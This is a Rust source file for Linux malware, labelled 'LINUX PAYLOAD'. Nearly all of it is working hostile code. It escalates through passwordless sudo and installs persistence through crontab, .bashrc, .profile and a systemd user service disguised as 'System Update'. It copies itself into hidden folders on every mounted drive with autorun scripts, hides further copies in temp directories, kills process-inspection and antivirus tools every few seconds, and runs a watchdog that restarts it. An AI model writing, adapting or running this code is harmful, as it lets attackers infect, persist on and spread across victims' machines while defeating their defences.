/**
 * LINUX PAYLOAD
 * Persistence and spreading for Linux systems
 */

use std::fs;
use std::io::Write;
use std::process::{Command, Stdio};
use std::thread;
use std::time::Duration;
use std::env;
use std::path::Path;

struct LinuxPayload {
    payload_path: String,
    home_dir: String,
}

impl LinuxPayload {
    fn new() -> Self {
        let payload_path = env::current_exe()
            .unwrap()
            .to_string_lossy()
            .to_string();
        
        let home_dir = env::var("HOME").unwrap_or_else(|_| "/tmp".to_string());
        
        LinuxPayload {
            payload_path,
            home_dir,
        }
    }
    
    fn run(&self) {
        println!("[*] Linux payload executing...");
        
        // Check if running as root
        if !self.is_root() {
            self.attempt_privilege_escalation();
        }
        
        // Install persistence
        self.install_persistence();
        
        // Spread to mounted drives
        self.spread_to_drives();
        
        // Hide itself
        self.hide_itself();
        
        // Start monitoring
        self.start_monitoring();
    }
    
    fn is_root(&self) -> bool {
        unsafe { libc::geteuid() == 0 }
    }
    
    fn attempt_privilege_escalation(&self) {
        // Try common privilege escalation techniques
        println!("[*] Attempting privilege escalation...");
        
        // Check for sudo
        let sudo_check = Command::new("sudo")
            .arg("-n")
            .arg("true")
            .status();
        
        if let Ok(status) = sudo_check {
            if status.success() {
                // Can run sudo without password
                let _ = Command::new("sudo")
                    .arg(&self.payload_path)
                    .spawn();
            }
        }
        
        // Try polkit exploitation (educational)
        // Would check for CVE-2021-3560 etc.
    }
    
    fn install_persistence(&self) {
        println!("[*] Installing persistence...");
        
        // Method 1: crontab
        let cron_cmd = format!("@reboot {}\n", self.payload_path);
        let mut child = Command::new("crontab")
            .arg("-")
            .stdin(Stdio::piped())
            .spawn()
            .unwrap();
        
        if let Some(mut stdin) = child.stdin.take() {
            let _ = stdin.write_all(cron_cmd.as_bytes());
        }
        
        // Method 2: .bashrc
        let bashrc_path = format!("{}/.bashrc", self.home_dir);
        if let Ok(mut file) = fs::OpenOptions::new()
            .append(true)
            .open(&bashrc_path) {
            let _ = writeln!(file, "\n# System update\n{} &", self.payload_path);
        }
        
        // Method 3: systemd user service
        let service_dir = format!("{}/.config/systemd/user", self.home_dir);
        let _ = fs::create_dir_all(&service_dir);
        
        let service_content = format!(
            "[Unit]\n\
             Description=System Update\n\
             \n\
             [Service]\n\
             ExecStart={}\n\
             Restart=always\n\
             \n\
             [Install]\n\
             WantedBy=default.target\n",
            self.payload_path
        );
        
        let service_path = format!("{}/system-update.service", service_dir);
        let _ = fs::write(&service_path, service_content);
        
        // Enable and start service
        let _ = Command::new("systemctl")
            .args(&["--user", "enable", "system-update"])
            .status();
        let _ = Command::new("systemctl")
            .args(&["--user", "start", "system-update"])
            .status();
        
        // Method 4: .profile
        let profile_path = format!("{}/.profile", self.home_dir);
        if let Ok(mut file) = fs::OpenOptions::new()
            .append(true)
            .open(&profile_path) {
            let _ = writeln!(file, "\n# System service\n{} &", self.payload_path);
        }
    }
    
    fn spread_to_drives(&self) {
        println!("[*] Spreading to mounted drives...");
        
        // Read /proc/mounts to find all mounted filesystems
        if let Ok(mounts) = fs::read_to_string("/proc/mounts") {
            for line in mounts.lines() {
                let parts: Vec<&str> = line.split_whitespace().collect();
                if parts.len() >= 2 {
                    let mount_point = parts[1];
                    
                    // Skip system directories
                    if mount_point.starts_with("/proc") || 
                       mount_point.starts_with("/sys") ||
                       mount_point.starts_with("/dev") {
                        continue;
                    }
                    
                    // Create hidden directory
                    let hidden_dir = format!("{}/.System", mount_point);
                    let _ = fs::create_dir_all(&hidden_dir);
                    
                    // Copy payload
                    let dest = format!("{}/.system-update", hidden_dir);
                    let _ = fs::copy(&self.payload_path, &dest);
                    
                    // Make executable
                    let _ = fs::set_permissions(&dest, fs::Permissions::from_mode(0o755));
                    
                    // Create autorun script for Linux
                    let autorun_path = format!("{}/.autorun", mount_point);
                    let autorun_content = format!(
                        "#!/bin/bash\n\
                         cd \"$(dirname \"$0\")\"\n\
                         ./.System/.system-update &\n"
                    );
                    let _ = fs::write(&autorun_path, autorun_content);
                    let _ = fs::set_permissions(&autorun_path, fs::Permissions::from_mode(0o755));
                    
                    // Hide with dot prefix
                    let hidden_autorun = format!("{}/.autorun", mount_point);
                    let _ = fs::rename(&autorun_path, &hidden_autorun);
                }
            }
        }
    }
    
    fn hide_itself(&self) {
        println!("[*] Hiding payload...");
        
        // Rename to look like system process
        if let Some(parent) = Path::new(&self.payload_path).parent() {
            let new_name = format!("{}/.systemd-update", parent.display());
            let _ = fs::rename(&self.payload_path, &new_name);
        }
        
        // Create multiple copies in hidden locations
        let hide_locations = vec![
            "/tmp/.cache",
            "/var/tmp/.system",
            "/dev/shm/.hidden",
        ];
        
        for loc in hide_locations {
            let _ = fs::create_dir_all(loc);
            let dest = format!("{}/.update", loc);
            let _ = fs::copy(&self.payload_path, &dest);
            let _ = fs::set_permissions(&dest, fs::Permissions::from_mode(0o755));
        }
    }
    
    fn start_monitoring(&self) {
        println!("[*] Starting monitoring threads...");
        
        // Monitor for security tools
        let payload = self.payload_path.clone();
        thread::spawn(move || {
            loop {
                let _ = Self::monitor_processes(&payload);
                thread::sleep(Duration::from_secs(5));
            }
        });
        
        // Watchdog to ensure persistence
        let payload = self.payload_path.clone();
        thread::spawn(move || {
            loop {
                let _ = Self::watchdog(&payload);
                thread::sleep(Duration::from_secs(30));
            }
        });
    }
    
    fn monitor_processes(payload: &str) {
        // Check for security tools
        let processes = vec![
            "htop", "top", "ps", "lsof", "strace",
            "gdb", "valgrind", "clamav", "rkhunter",
        ];
        
        for proc in processes {
            let output = Command::new("pgrep")
                .arg(proc)
                .output();
            
            if let Ok(out) = output {
                if !out.stdout.is_empty() {
                    // Kill the process
                    let _ = Command::new("pkill")
                        .arg("-f")
                        .arg(proc)
                        .status();
                }
            }
        }
    }
    
    fn watchdog(payload: &str) {
        // Check if payload is running
        let output = Command::new("pgrep")
            .arg("-f")
            .arg(payload)
            .output();
        
        if let Ok(out) = output {
            if out.stdout.is_empty() {
                // Restart payload
                let _ = Command::new(payload)
                    .arg("--daemon")
                    .spawn();
            }
        }
    }
}

fn main() {
    // Daemonize if --daemon not passed
    let args: Vec<String> = env::args().collect();
    if args.len() == 1 || args[1] != "--daemon" {
        // Fork to background
        if unsafe { libc::fork() } == 0 {
            // Child process
            let payload = LinuxPayload::new();
            payload.run();
            
            // Keep running
            loop {
                thread::sleep(Duration::from_secs(60));
            }
        }
    } else {
        // Already daemonized
        let payload = LinuxPayload::new();
        payload.run();
        
        loop {
            thread::sleep(Duration::from_secs(60));
        }
    }
}